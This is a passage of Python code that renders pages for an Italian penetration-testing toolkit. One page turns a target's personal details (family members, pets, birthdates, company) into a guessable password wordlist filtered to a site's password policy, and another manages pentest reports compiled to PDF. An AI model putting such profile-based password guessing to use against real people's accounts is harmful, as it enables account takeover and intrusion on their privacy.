.burp-result textarea{width:100%;height:300px;background:var(--bg);color:var(--text);border:1px solid var(--border);border-radius:4px;font-family:'Fira Mono',monospace;font-size:13px;padding:10px;resize:vertical;outline:none;box-sizing:border-box}
.burp-policy-row{display:flex;gap:16px;flex-wrap:wrap;margin:8px 0}
.burp-policy-row label{display:flex;align-items:center;gap:6px;font-size:13px;color:var(--text2);cursor:pointer}
.burp-policy-row input[type="checkbox"]{accent-color:var(--accent)}
.burp-stats{display:flex;gap:16px;margin:8px 0 12px;font-size:13px;color:var(--text2);align-items:center;flex-wrap:wrap}
.burp-stats .count{color:var(--green,#4c9);font-weight:600}
.burp-level-desc{font-size:12px;color:var(--text2);margin:4px 0 12px}
</style>

<div id="burp-form">
<!-- Target -->
<div class="burp-section">
  <div class="burp-section-title">Target</div>
  <div class="burp-field"><label>Nome *</label><input type="text" id="b-first" placeholder="es. Mario"></div>
  <div class="burp-field"><label>Cognome</label><input type="text" id="b-last" placeholder="es. Rossi"></div>
  <div class="burp-field"><label>Soprannome</label><input type="text" id="b-nick" placeholder="es. SuperMario"></div>
  <div class="burp-field"><label>Data di nascita</label><input type="text" id="b-birth" placeholder="GG/MM/AAAA"></div>
</div>

<!-- Partners -->
<div class="burp-section">
  <div class="burp-section-title">Partner</div>
  <div id="b-partners"></div>
  <button class="burp-add-btn" onclick="addPerson('partners')">+ Aggiungi partner</button>
</div>

<!-- Children -->
<div class="burp-section">
  <div class="burp-section-title">Figli</div>
  <div id="b-children"></div>
  <button class="burp-add-btn" onclick="addPerson('children')">+ Aggiungi figlio/a</button>
</div>

<!-- Siblings -->
<div class="burp-section">
  <div class="burp-section-title">Fratelli / Sorelle</div>
  <div id="b-siblings"></div>
  <button class="burp-add-btn" onclick="addPerson('siblings')">+ Aggiungi fratello/sorella</button>
</div>

<!-- Parents -->
<div class="burp-section">
  <div class="burp-section-title">Genitori</div>
  <div id="b-parents"></div>
  <button class="burp-add-btn" onclick="addPerson('parents')">+ Aggiungi genitore</button>
</div>

<!-- Pets -->
<div class="burp-section">
  <div class="burp-section-title">Animali domestici</div>
  <div class="burp-field"><label>Nomi (virgola)</label><input type="text" id="b-pets" placeholder="es. Fido, Rex"></div>
</div>

<!-- Company + Keywords -->
<div class="burp-section">
  <div class="burp-section-title">Altro</div>
  <div class="burp-field"><label>Azienda</label><input type="text" id="b-company" placeholder="es. AcmeCorp"></div>
  <div class="burp-field"><label>Parole chiave</label><input type="text" id="b-keywords" placeholder="es. calcio, juventus, hacker"></div>
</div>

<!-- Policy -->
<div class="burp-section">
  <div class="burp-section-title">Filtro Policy <span style="font-weight:400;font-size:12px;color:var(--text2)">— regole del sito target (tieni solo password valide)</span></div>
  <div class="burp-field"><label>Min lunghezza</label><input type="number" id="b-minlen" value="0" min="0" style="width:80px;flex:none"></div>
  <div class="burp-field"><label>Max lunghezza</label><input type="number" id="b-maxlen" value="0" min="0" style="width:80px;flex:none"></div>
  <div class="burp-policy-row">
    <label><input type="checkbox" id="b-req-alpha" checked> Includi lettere</label>
    <label><input type="checkbox" id="b-req-upper" checked> Includi maiuscole</label>
    <label><input type="checkbox" id="b-req-digit" checked> Includi numeri</label>
    <label><input type="checkbox" id="b-req-special" checked> Includi speciali (!@#$)</label>
  </div>
</div>

<!-- Level + Generate -->
<div class="burp-section" style="border-bottom:none">
  <div class="burp-section-title">Livello</div>
  <div class="burp-level-row">
    <button class="burp-level-btn" data-level="fast" onclick="setLevel(this)">Fast</button>
    <button class="burp-level-btn active" data-level="medium" onclick="setLevel(this)">Medium</button>
    <button class="burp-level-btn" data-level="full" onclick="setLevel(this)">Full</button>
  </div>
  <div class="burp-level-desc" id="b-level-desc">~2k-15k password — cross-group, leet parziale, prefissi</div>
  <div id="b-estimates" style="display:none;margin:10px 0;font-size:13px;color:var(--text2)">
    <span style="margin-right:16px">fast: <b id="b-est-fast">-</b></span>
    <span style="margin-right:16px">medium: <b id="b-est-medium">-</b></span>
    <span>full: <b id="b-est-full">-</b></span>
  </div>
  <div style="margin-top:16px">
    <button class="burp-generate-btn" id="b-gen-btn" onclick="doGenerate()">Genera Wordlist</button>
    <span id="b-spinner" style="display:none;margin-left:12px;color:var(--text2)">Generazione...</span>
  </div>
</div>

<!-- Results -->
<div class="burp-result" id="b-result" style="display:none">
  <div class="burp-stats">
    <span>Password generate: <span class="count" id="b-count">0</span></span>
    <button class="burp-add-btn" onclick="downloadWordlist()">Download .txt</button>
    <button class="burp-add-btn" onclick="copyWordlist()">Copia</button>
  </div>
  <textarea id="b-output" readonly></textarea>
</div>
</div>
</div>

<script>
(function(){
  var level='medium';
  var generated=[];
  var LEVEL_DESC={
    fast:'combo base, suffissi comuni',
    medium:'cross-group, leet parziale, prefissi',
    full:'tutto: permutazioni, leet, reverse'
  };
  var lastEstimates=null;

  function updateLevelDesc(){
    var desc=LEVEL_DESC[level]||'';
    if(lastEstimates&&lastEstimates[level]){
      desc=lastEstimates[level].toLocaleString()+' password — '+desc;
    }
    document.getElementById('b-level-desc').textContent=desc;
  }

  window.setLevel=function(btn){
    document.querySelectorAll('.burp-level-btn').forEach(function(b){b.classList.remove('active')});
    btn.classList.add('active');
    level=btn.dataset.level;
    updateLevelDesc();
  };

  window.addPerson=function(group){
    var container=document.getElementById('b-'+group);
    var idx=container.children.length;
    var block=document.createElement('div');
    block.className='burp-family-block';
    block.innerHTML=
      '<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:8px">'+
      '<span style="font-size:12px;color:var(--text2)">#'+(idx+1)+'</span>'+
      '<button class="burp-remove-btn" onclick="this.closest(\\'.burp-family-block\\').remove()">&times;</button>'+
      '</div>'+
      '<div class="burp-field"><label>Nome</label><input type="text" class="fp-name" placeholder="Nome"></div>'+
      '<div class="burp-field"><label>Cognome</label><input type="text" class="fp-surname" placeholder="Cognome"></div>'+
      '<div class="burp-field"><label>Soprannome</label><input type="text" class="fp-nick" placeholder="Soprannome"></div>'+
      '<div class="burp-field"><label>Data nascita</label><input type="text" class="fp-birth" placeholder="GG/MM/AAAA"></div>';
    container.appendChild(block);
  };

  function collectPeople(group){
    var blocks=document.querySelectorAll('#b-'+group+' .burp-family-block');
    var people=[];
    blocks.forEach(function(b){
      var name=b.querySelector('.fp-name').value.trim();
      if(!name)return;
      people.push({
        name:name,
        surname:b.querySelector('.fp-surname').value.trim(),
        nickname:b.querySelector('.fp-nick').value.trim(),
        birthdate:b.querySelector('.fp-birth').value.trim()
      });
    });
    return people;
  }

  function buildProfile(){
    return {
      first_name:document.getElementById('b-first').value.trim(),
      last_name:document.getElementById('b-last').value.trim(),
      nickname:document.getElementById('b-nick').value.trim(),
      birthdate:document.getElementById('b-birth').value.trim(),
      partners:collectPeople('partners'),
      children:collectPeople('children'),
      siblings:collectPeople('siblings'),
      parents:collectPeople('parents'),
      pets:document.getElementById('b-pets').value.split(',').map(function(s){return s.trim()}).filter(Boolean),
      company:document.getElementById('b-company').value.trim(),
      keywords:document.getElementById('b-keywords').value.split(',').map(function(s){return s.trim()}).filter(Boolean),
      min_length:parseInt(document.getElementById('b-minlen').value)||0,
      max_length:parseInt(document.getElementById('b-maxlen').value)||0,
      allow_alpha:document.getElementById('b-req-alpha').checked,
      allow_upper:document.getElementById('b-req-upper').checked,
      allow_digit:document.getElementById('b-req-digit').checked,
      allow_special:document.getElementById('b-req-special').checked
    };
  }

  window.doGenerate=function(){
    var profile=buildProfile();
    if(!profile.first_name){alert('Nome obbligatorio');return;}
    var btn=document.getElementById('b-gen-btn');
    var spinner=document.getElementById('b-spinner');
    btn.disabled=true;
    spinner.style.display='inline';
    spinner.textContent='Calcolo stime...';
    doEstimate(function(){
      spinner.textContent='Generazione...';
      fetch('/api/burp/generate',{
        method:'POST',
        headers:{'Content-Type':'application/json'},
        body:JSON.stringify({profile:profile,level:level})
      })
    .then(function(r){return r.json()})
    .then(function(data){
      if(data.ok){
        generated=data.passwords;
        document.getElementById('b-count').textContent=generated.length.toLocaleString();
        document.getElementById('b-output').value=generated.join('\\n');
        document.getElementById('b-result').style.display='block';
      }else{
        alert('Errore: '+(data.error||'sconosciuto'));
      }
    })
    .catch(function(e){alert('Errore di rete: '+e.message)})
    .finally(function(){btn.disabled=false;spinner.style.display='none'});
    });
  };

  window.downloadWordlist=function(){
    var blob=new Blob([generated.join('\\n')],{type:'text/plain'});
    var url=URL.createObjectURL(blob);
    var a=document.createElement('a');
    a.href=url;
    a.download=(document.getElementById('b-first').value.trim()||'target')+'_burp.txt';
    a.click();
    URL.revokeObjectURL(url);
  };

  window.copyWordlist=function(){
    navigator.clipboard.writeText(generated.join('\\n')).then(function(){
      var btn=event.target;
      var old=btn.textContent;
      btn.textContent='Copiato!';
      setTimeout(function(){btn.textContent=old},1500);
    });
  };

  window.doEstimate=function(cb){
    var profile=buildProfile();
    if(!profile.first_name){if(cb)cb();return;}
    fetch('/api/burp/estimate',{
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body:JSON.stringify({profile:profile})
    })
    .then(function(r){return r.json()})
    .then(function(data){
      if(data.ok){
        lastEstimates=data.counts;
        document.getElementById('b-est-fast').textContent=data.counts.fast.toLocaleString();
        document.getElementById('b-est-medium').textContent=data.counts.medium.toLocaleString();
        document.getElementById('b-est-full').textContent=data.counts.full.toLocaleString();
        document.getElementById('b-estimates').style.display='block';
        updateLevelDesc();
        if(cb)cb();
      }
    })
    .catch(function(){if(cb)cb()});
  };

  var _estTimer=null;
  function scheduleEstimate(){
    clearTimeout(_estTimer);
    _estTimer=setTimeout(function(){doEstimate()},600);
  }
  document.querySelectorAll('#b-first,#b-last,#b-nick,#b-birth,#b-pets,#b-company,#b-keywords,#b-minlen,#b-maxlen').forEach(function(el){
    el.addEventListener('input',scheduleEstimate);
  });
  document.querySelectorAll('#b-req-alpha,#b-req-upper,#b-req-digit,#b-req-special').forEach(function(el){
    el.addEventListener('change',scheduleEstimate);
  });
  var _famObs=new MutationObserver(function(muts){
    var dominated=false;
    muts.forEach(function(m){if(m.addedNodes.length||m.removedNodes.length)dominated=true;});
    if(dominated)scheduleEstimate();
  });
  ['b-partners','b-children','b-siblings','b-parents'].forEach(function(id){
    _famObs.observe(document.getElementById(id),{childList:true,subtree:true});
  });
  document.addEventListener('input',function(e){
    if(e.target.classList.contains('fp-name')||e.target.classList.contains('fp-surname')||
       e.target.classList.contains('fp-nick')||e.target.classList.contains('fp-birth')){
      scheduleEstimate();
    }
  });

  function autoSlashDate(input){
    input.addEventListener('input',function(){
      var v=this.value.replace(/[^0-9]/g,'');
      if(v.length>2)v=v.slice(0,2)+'/'+v.slice(2);
      if(v.length>5)v=v.slice(0,5)+'/'+v.slice(5);
      if(v.length>10)v=v.slice(0,10);
      this.value=v;
    });
  }
  autoSlashDate(document.getElementById('b-birth'));
  var obs=new MutationObserver(function(){
    document.querySelectorAll('.fp-birth').forEach(function(el){
      if(!el.dataset.slashed){el.dataset.slashed='1';autoSlashDate(el);}
    });
  });
  obs.observe(document.body,{childList:true,subtree:true});

  document.addEventListener('keydown',function(e){
    if(e.key!=='Enter')return;
    var t=e.target;
    if(t.tagName!=='INPUT'||t.type==='checkbox'||t.type==='radio')return;
    e.preventDefault();
    var form=document.getElementById('burp-form');
    if(!form)return;
    var inputs=Array.from(form.querySelectorAll('input:not([type=checkbox]):not([type=radio]):not([type=hidden]),select,textarea'));
    var idx=inputs.indexOf(t);
    if(idx>=0&&idx<inputs.length-1){inputs[idx+1].focus();}
  });
})();
</script>
"""
    return _base_html("BURP", body, active="burp")


# ---------------------------------------------------------------------------
# Report — pagine SLWeb
# ---------------------------------------------------------------------------

def _report_sev_css() -> str:
    return """
.sev{padding:1px 8px;border-radius:4px;font-size:11px;font-weight:700;white-space:nowrap}
.sev-critical{background:rgba(248,81,73,.18);color:#ff7b72;border:1px solid rgba(248,81,73,.4)}
.sev-high{background:rgba(248,81,73,.12);color:#f85149;border:1px solid rgba(248,81,73,.35)}
.sev-medium{background:rgba(210,153,34,.12);color:#d29922;border:1px solid rgba(210,153,34,.35)}
.sev-low{background:rgba(63,185,80,.12);color:#3fb950;border:1px solid rgba(63,185,80,.35)}
.sev-info{background:rgba(63,185,80,.12);color:#3fb950;border:1px solid rgba(63,185,80,.35)}
.report-section{border:1px solid var(--border);border-radius:8px;padding:18px 20px;margin-bottom:20px;background:var(--surface)}
.report-section-title{font-size:14px;font-weight:700;color:var(--accent);margin-bottom:12px}
.report-field{display:flex;gap:8px;margin-bottom:10px;align-items:center}
.report-field label{width:130px;flex-shrink:0;color:var(--text2);font-size:13px}
.report-field input[type="text"]{flex:1;background:var(--bg);color:var(--text);border:1px solid var(--border);border-radius:4px;padding:8px 10px;font-family:inherit;font-size:13px;outline:none}
.report-field input:focus{border-color:var(--accent)}
.report-row{display:flex;align-items:center;gap:10px;padding:10px 12px;border:1px solid var(--border);border-radius:6px;margin-bottom:8px;background:var(--bg);flex-wrap:wrap}
.report-row .rname{font-weight:700;color:var(--text)}
.report-row .rclient{color:var(--text2);font-size:12px;flex:1;min-width:120px}
.report-row .tag{font-size:11px;padding:1px 8px;border-radius:4px;border:1px solid var(--border);color:var(--text2)}
.report-row .tag.pdf{color:var(--green);border-color:rgba(63,185,80,.4)}
.report-msg{margin-top:10px;font-size:13px;min-height:18px}
.report-msg.ok{color:var(--green)}
.report-msg.err{color:var(--red)}
.report-preview{--rpc:#0F4068;--rpc2:#2D5F8A;--rpdark:#0F2A44;--rpborder:#D5DEE8;--rpbg:#E9F0F7;--rpzebra:#F3F6FA;border:1px solid var(--border);border-radius:8px;background:#fff;color:#1a1a1a;padding:16px 20px;max-height:600px;overflow-y:auto;font-family:Georgia,'Times New Roman',serif;font-size:13px;line-height:1.45}
.report-preview h1,.report-preview h2,.report-preview h3{color:var(--rpc);font-family:'Segoe UI',Arial,sans-serif;margin:12px 0 6px}
.report-preview h1{font-size:18px;border-bottom:2px solid var(--rpc);padding-bottom:3px}
.report-preview h2{font-size:15px}
.report-preview h3{font-size:13px;color:var(--rpc2)}
.report-preview p{margin:0 0 6px}
.report-preview a{color:var(--rpc2)}
.report-preview strong{color:var(--rpdark)}
.report-preview table{border-collapse:collapse;width:100%;margin:6px 0;font-size:11px}
.report-preview th,.report-preview td{border:1px solid var(--rpborder);padding:3px 6px;text-align:left;vertical-align:top}
.report-preview th{background:var(--rpc);color:#fff;font-family:'Segoe UI',Arial,sans-serif}
.report-preview tr:nth-child(even) td{background:var(--rpzebra)}
.report-preview code{background:var(--rpbg);padding:1px 4px;border-radius:3px;font-size:11px;color:#b03a48}
.report-preview pre{background:#f4f6f8;border:1px solid var(--rpborder);border-left:3px solid var(--rpc);border-radius:5px;padding:6px 10px;overflow-x:auto;margin:6px 0;font-size:11px}
.report-preview pre code{background:none;color:#333;padding:0}
.report-preview blockquote{border-left:3px solid var(--rpc);margin:8px 0;padding:2px 12px;color:#555;background:#f7f9fb}
.report-preview img{max-width:100%}
.report-preview hr{border:none;border-top:1px dashed var(--rpborder);margin:10px 0}
.report-preview .sev-critical{background:#b91c1c;color:#fff;border:none}
.report-preview .sev-high{background:#dc2626;color:#fff;border:none}
.report-preview .sev-medium{background:#d97706;color:#fff;border:none}
.report-preview .sev-low{background:#2563eb;color:#fff;border:none}
.report-preview .sev-info{background:#059669;color:#fff;border:none}
.report-preview .fcard{border:1px solid var(--rpborder);border-left:3px solid var(--rpc);border-radius:6px;margin:8px 0;font-family:'Segoe UI',Arial,sans-serif;font-size:11.5px;overflow:hidden}
.report-preview .frow{display:flex;border-bottom:1px solid var(--rpborder)}
.report-preview .frow:last-child{border-bottom:none}
.report-preview .frow:nth-child(even){background:var(--rpzebra)}
.report-preview .fk{width:140px;flex-shrink:0;background:var(--rpc);color:#fff;font-weight:700;padding:4px 8px}
.report-preview .frow:nth-child(even) .fk{background:var(--rpc)}
.report-preview .fv{padding:4px 8px;flex:1;min-width:0;word-wrap:break-word}
.report-preview figure{margin:8px 0;text-align:center}
.report-preview figcaption{font-style:italic;font-size:11px;color:#5A6B7C;margin-top:3px}
.rp-cover{position:relative;background:linear-gradient(160deg,#fdfdff 60%,var(--rpbg));border:1px solid var(--rpborder);border-radius:6px;padding:36px 28px 60px;margin-bottom:18px;text-align:center;font-family:'Segoe UI',Arial,sans-serif}
.rp-cover-client{display:inline-block;background:var(--rpbg);color:var(--rpc);padding:8px 22px;font-size:14px;font-weight:700;letter-spacing:3px;text-transform:uppercase}
.rp-cover-title{margin-top:22px;font-size:19px;font-weight:700;color:var(--rpc);line-height:1.5}
.rp-cover-meta{position:absolute;bottom:26px;right:20px;text-align:right;font-size:11px;color:#44576B}
.rp-cover-meta strong{color:var(--rpc);font-size:12px}
.rp-cover-foot{position:absolute;bottom:0;left:0;right:0;border-top:1px dotted var(--rpborder);padding:5px;font-size:9px;color:#5A6B7C}
.rp-cover-foot strong{color:var(--rpc)}
.report-cmd{background:var(--bg);border:1px solid var(--border);border-radius:6px;padding:10px 14px;font-size:13px;margin:6px 0}
.report-cmd .c{color:var(--accent)}
.msf-result{border:1px solid var(--border);border-radius:6px;padding:8px 12px;margin-bottom:6px;background:var(--bg);font-size:12px}
.msf-result .msf-name{font-weight:700;color:var(--text)}
.msf-result .msf-desc{color:var(--text2);margin-top:2px}
.msf-result .msf-cve{color:var(--accent);font-family:monospace}
.fimg-row{display:flex;gap:8px;align-items:center;margin-bottom:6px;font-size:12px}
.fimg-row .fimg-path{color:var(--text2);flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
"""


# Editor Markdown "vero" (textarea con syntax highlight sovrapposto, scorciatoie
# da tastiera, status bar) — nessuna dipendenza esterna, funziona offline.
_JS_MD_EDITOR = r"""
function _mdHlEsc(s){ return s.replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;'); }
function mdHighlight(src){
  var lines = src.split('\n'), out = [], inFence = false, inCom = false;
  for (var i = 0; i < lines.length; i++){
    var raw = lines[i], l = _mdHlEsc(raw);
    if (inFence){
      out.push('<span class="tk-fence">' + l + '</span>');
      if (/^\s*```/.test(raw)) inFence = false;
      continue;
    }
    if (/^\s*```/.test(raw)){ inFence = true; out.push('<span class="tk-fence">' + l + '</span>'); continue; }
    if (inCom){
      out.push('<span class="tk-com">' + l + '</span>');
      if (raw.indexOf('-->') >= 0) inCom = false;
      continue;
    }
    if (/^\s*<!--/.test(raw) && raw.indexOf('-->') < 0){ inCom = true; out.push('<span class="tk-com">' + l + '</span>'); continue; }
    l = l.replace(/(`+)([^`]*?)\1/g, '<span class="tk-code">$1$2$1</span>');
    l = l.replace(/!\[([^\]]*)\]\(([^)]*)\)/g, '<span class="tk-link">![$1]($2)</span>');
    l = l.replace(/\[([^\]]+)\]\(([^)]*)\)/g, '<span class="tk-link">[$1]($2)</span>');
    l = l.replace(/\*\*([^*]+)\*\*/g, '<span class="tk-b">**$1**</span>');
    l = l.replace(/(^|[^*])\*([^*\n]+)\*(?!\*)/g, '$1<span class="tk-i">*$2*</span>');
    if (/^\s*<!--/.test(raw)) l = '<span class="tk-com">' + l + '</span>';
    else if (/^\s*#{1,6}\s/.test(raw)) l = '<span class="tk-h">' + l + '</span>';
    else if (/^\s*(\|.*\|)\s*$/.test(raw)) l = '<span class="tk-tbl">' + l + '</span>';
    else if (/^\s*([-*+]|\d+\.)\s/.test(raw)) l = l.replace(/^(\s*)([-*+]|\d+\.)/, '$1<span class="tk-list">$2</span>');
    else if (/^\s*:\s+(Tabella|Figura)/.test(raw)) l = '<span class="tk-cap">' + l + '</span>';
    else if (/^\s*(---|\*\*\*|___)\s*$/.test(raw)) l = '<span class="tk-h">' + l + '</span>';
    out.push(l);
  }
  return out.join('\n');
}
function mdSyncScroll(){
  var ta = document.getElementById('w-md'), hl = document.getElementById('w-md-hl');
  if (!ta || !hl) return;
  hl.scrollTop = ta.scrollTop; hl.scrollLeft = ta.scrollLeft;
}
function mdStatus(){
  var ta = document.getElementById('w-md'), st = document.getElementById('w-md-status');
  if (!ta || !st) return;
  var pos = ta.selectionStart || 0, upto = ta.value.substring(0, pos);
  var line = upto.split('\n').length, col = pos - upto.lastIndexOf('\n');
  st.textContent = 'Riga ' + line + ', Col ' + col + ' · ' + ta.value.length + ' caratteri';
}
function mdSyncEditor(){
  var ta = document.getElementById('w-md'), code = document.getElementById('w-md-code');
  if (!ta || !code) return;
  code.innerHTML = mdHighlight(ta.value) + '\n';
  mdSyncScroll(); mdStatus();
}
function mdKeydown(e){
  var ta = e.target;
  if (e.key === 'Tab'){
    e.preventDefault();
    var s = ta.selectionStart;
    ta.value = ta.value.substring(0, s) + '  ' + ta.value.substring(ta.selectionEnd);
    ta.selectionStart = ta.selectionEnd = s + 2;
    mdSyncEditor(); schedulePreview();
  } else if (e.key === 'Enter'){
    var s2 = ta.selectionStart, upto = ta.value.substring(0, s2);
    var cur = upto.substring(upto.lastIndexOf('\n') + 1);
    var m = /^(\s*)([-*+]|\d+\.)\s+/.exec(cur);
    if (m){
      e.preventDefault();
      var marker = m[2];
      if (cur.trim() === marker){
        var ns = s2 - cur.length;
        ta.value = ta.value.substring(0, ns) + '\n' + ta.value.substring(s2);
        ta.selectionStart = ta.selectionEnd = ns + 1;
      } else {
        var next = /\d+\./.test(marker) ? (parseInt(marker, 10) + 1) + '.' : marker;
        var ins = '\n' + m[1] + next + ' ';
        ta.value = ta.value.substring(0, s2) + ins + ta.value.substring(ta.selectionEnd);
        ta.selectionStart = ta.selectionEnd = s2 + ins.length;
      }
      mdSyncEditor(); schedulePreview();
    }
  } else if ((e.ctrlKey || e.metaKey) && !e.shiftKey){
    var k = e.key.toLowerCase();
    if (k === 'b'){ e.preventDefault(); mdInsert('w-md', '**', '**', 'grassetto'); }
    else if (k === 'i'){ e.preventDefault(); mdInsert('w-md', '*', '*', 'corsivo'); }
    else if (k === 'e'){ e.preventDefault(); mdInsert('w-md', '`', '`', 'comando'); }
    else if (k === 'k'){ e.preventDefault(); mdInsert('w-md', '[', '](https://)', 'testo link'); }
  }
}
"""


def _page_report() -> str:
    from lib.report import list_reports, TEMPLATE_MD
    reports = list_reports()

    rows = ""
    from lib.report import BOX_LABEL
    for r in reports:
        slug = html.escape(r["slug"])
        client = html.escape(r["client"] or r["slug"])
        pdf_tag = '<span class="tag pdf">PDF pronto</span>' if r["pdf"] else '<span class="tag">nessun PDF</span>'
        ev_tag = f'<span class="tag">{r["evidence"]} evidenze</span>' if r["evidence"] else ""
        box_tag = f'<span class="tag">{html.escape(BOX_LABEL.get(r["box"], ""))}</span>' if r["box"] else ""
        f_tag = f'<span class="tag">{r["n_findings"]} finding</span>' if r["n_findings"] else ""
        pdf_btn = f'<a class="btn" href="/report/pdf/{slug}" target="_blank">PDF</a>' if r["pdf"] else ""
        rows += f"""<div class="report-row" data-slug="{slug}">
<span class="rname">{slug}</span><span class="rclient">{client}</span>{box_tag}{f_tag}{pdf_tag}{ev_tag}
<a class="btn btn-primary" href="/report/wizard/{slug}">Compila</a>
<a class="btn" href="/report/view/{slug}">Anteprima</a>
{pdf_btn}
<button class="btn" onclick="buildReport('{slug}',this)">Build PDF</button>
<button class="btn btn-danger" onclick="deleteReport('{slug}')">Elimina</button>
</div>"""
    if not rows:
        rows = '<p style="color:var(--text2);padding:8px 0">Nessun report ancora. Creane uno dal form qui sopra &mdash; oppure da console con <code>report new "Cliente"</code>.</p>'

    body = f"""<div class="container">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> Report</div>
<div class="page-title">Report</div>
<div class="page-sub">Report di penetration test in Markdown &rarr; PDF (template SLCtrl)</div>
<style>{_report_sev_css()}</style>

<div class="report-section">
  <div class="report-section-title">Come funziona</div>
  <p style="font-size:13px;color:var(--text2);margin-bottom:8px">
  Un <strong style="color:var(--text)">report</strong> &egrave; il documento finale del tuo penetration test:
  executive summary, walkthrough della compromissione, finding con severit&agrave; e remediation.
  Lo scrivi in <strong style="color:var(--text)">Markdown</strong> partendo dal template SLCtrl e lo compili in
  <strong style="color:var(--text)">PDF</strong> con un click (pandoc + weasyprint).</p>
  <div class="report-cmd">$ <span class="c">report new "Acme Corp"</span>&nbsp;&nbsp;<span style="color:var(--text2)"># crea il report</span></div>
  <div class="report-cmd">$ <span class="c">report edit acme-corp</span>&nbsp;&nbsp;<span style="color:var(--text2)"># lo apre in VS Code per editarlo</span></div>
  <div class="report-cmd">$ <span class="c">report build acme-corp</span>&nbsp;&nbsp;<span style="color:var(--text2)"># genera il PDF finale</span></div>
  <p style="font-size:12px;color:var(--text2);margin-top:8px">Gli screenshot vanno in <code>reports/&lt;cliente&gt;/evidence/</code>.
  Severit&agrave;: <span class="sev sev-critical">Critica</span> <span class="sev sev-high">Alta</span>
  <span class="sev sev-medium">Media</span> <span class="sev sev-low">Bassa</span> <span class="sev sev-info">Info</span></p>
  <p style="font-size:12px;color:var(--text2);margin-top:6px">I finding possono essere cercati nel
  <strong style="color:var(--text)">db locale di Metasploit</strong> (CVE e moduli, tutto offline — nessuna chiamata a Internet):
  il wizard precompila titolo, descrizione, severit&agrave; e riferimenti.
  Le sezioni lasciate vuote nel wizard <strong style="color:var(--text)">non compaiono nel PDF</strong> (n&eacute; titoli n&eacute; spazi).
  Dalla sezione <strong style="color:var(--text)">Stile</strong> del wizard gestisci colori del report, logo, autore, azienda e firma.</p>
</div>

<div class="report-section">
  <div class="report-section-title">Nuovo report</div>
  <div class="report-field"><label>Cliente *</label><input type="text" id="r-client" placeholder='es. Acme Corp'></div>
  <div class="report-field"><label>Tipo di test</label><input type="text" id="r-type" placeholder="Penetration Test Interno"></div>
  <div class="report-field"><label>Tipo di box</label>
    <select id="r-box" style="flex:1;background:var(--bg);color:var(--text);border:1px solid var(--border);border-radius:4px;padding:8px 10px;font-family:inherit;font-size:13px">
      <option value="black">Black box — nessuna conoscenza preliminare</option>
      <option value="grey">Grey box — conoscenza/credenziali parziali</option>
      <option value="white">White box — piena visibilità sull'ambiente</option>
    </select></div>
  <div class="report-field"><label>Dominio</label><input type="text" id="r-domain" placeholder="vuoto = derivato dal cliente (es. ACME.LOCAL)"></div>
  <button class="btn btn-primary" onclick="createReport()">+ Crea report</button>
  <span style="font-size:12px;color:var(--text2);margin-left:10px">poi compilalo sezione per sezione con il <strong>wizard</strong> (pulsante Compila)</span>
  <div class="report-msg" id="r-msg"></div>
</div>

<div class="report-section">
  <div class="report-section-title">I tuoi report ({len(reports)})</div>
  <div id="r-list">{rows}</div>
</div>

<div class="report-section">
  <div class="report-section-title">Anteprima del template</div>
  <p style="font-size:12px;color:var(--text2);margin-bottom:10px">Questo &egrave; il documento da cui parte ogni nuovo report — <strong style="color:var(--text)">anteprima WYSIWYG identica al PDF finale</strong> (pandoc + tema SLCtrl).</p>
  <iframe id="r-preview" src="/report/template-html" title="Anteprima template"
   style="width:100%;min-height:600px;border:1px solid var(--border);border-radius:8px;background:#fff"></iframe>
</div>
</div>
<script>
function msg(t, ok) {{
  var el = document.getElementById('r-msg');
  el.textContent = t; el.className = 'report-msg ' + (ok ? 'ok' : 'err');
}}
function createReport() {{
  var client = document.getElementById('r-client').value.trim();
  var rtype = document.getElementById('r-type').value.trim();
  if (!client) {{ msg('Inserisci il nome del cliente.', false); return; }}
  fetch('/api/report/new', {{
    method: 'POST', headers: {{'Content-Type': 'application/json'}},
    body: JSON.stringify({{client: client, rtype: rtype,
                          box: document.getElementById('r-box').value,
                          domain: document.getElementById('r-domain').value.trim()}})
  }}).then(r => r.json()).then(d => {{
    if (d.ok) {{ msg('Report creato: ' + d.slug + ' — apro il wizard…', true); setTimeout(() => location.href = '/report/wizard/' + d.slug, 800); }}
    else msg(d.error || 'Errore', false);
  }}).catch(() => msg('Errore di rete', false));
}}
function buildReport(slug, btn) {{
  btn.disabled = true; btn.textContent = 'Build…';
  fetch('/api/report/build', {{
    method: 'POST', headers: {{'Content-Type': 'application/json'}},
    body: JSON.stringify({{slug: slug}})
  }}).then(r => r.json()).then(d => {{
    btn.disabled = false; btn.textContent = 'Build PDF';
    if (d.ok) {{ alert('PDF generato!'); location.reload(); }}
    else alert('Build fallito:\\n' + (d.error || 'errore'));
  }}).catch(() => {{ btn.disabled = false; btn.textContent = 'Build PDF'; alert('Errore di rete'); }});
}}
function deleteReport(slug) {{
  if (!confirm('Eliminare il report "' + slug + '"? (file .md, PDF ed evidenze)')) return;
  fetch('/api/report/delete', {{
    method: 'POST', headers: {{'Content-Type': 'application/json'}},
    body: JSON.stringify({{slug: slug}})
  }}).then(r => r.json()).then(d => {{
    if (d.ok) location.reload(); else alert(d.error || 'Errore');
  }}).catch(() => alert('Errore di rete'));
}}
</script>"""
    return _base_html("Report", body, active="report")


def _page_report_view(slug: str) -> str:
    from lib.report import find_report
    rep = find_report(slug)
    if rep is None:
        return _base_html("Report non trovato", '<div class="container"><div class="page-title">Report non trovato</div><p style="margin-top:12px"><a href="/report">Torna ai report</a></p></div>', active="report")
    title = html.escape(rep["client"] or rep["slug"])
    slug_e = html.escape(rep["slug"])
    pdf = rep["pdf"]
    pdf_btn = f'<a class="btn" href="/report/pdf/{slug_e}" target="_blank">Apri PDF</a>' if pdf else ""
    body = f"""<div class="container" style="max-width:1000px">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> <a href="/report">Report</a> <span>/</span> {slug_e}</div>
<div class="page-title">{title}</div>
<div class="page-sub">Anteprima del report &mdash; modifica con <code>report edit {slug_e}</code> (VS Code)</div>
<style>{_report_sev_css()}</style>
<div class="btn-group">
<a class="btn" href="/report">← Tutti i report</a>
<a class="btn" href="/report/raw/{slug_e}">Scarica .md</a>
{pdf_btn}
<button class="btn btn-primary" onclick="buildReport('{slug_e}',this)">Build PDF</button>
</div>
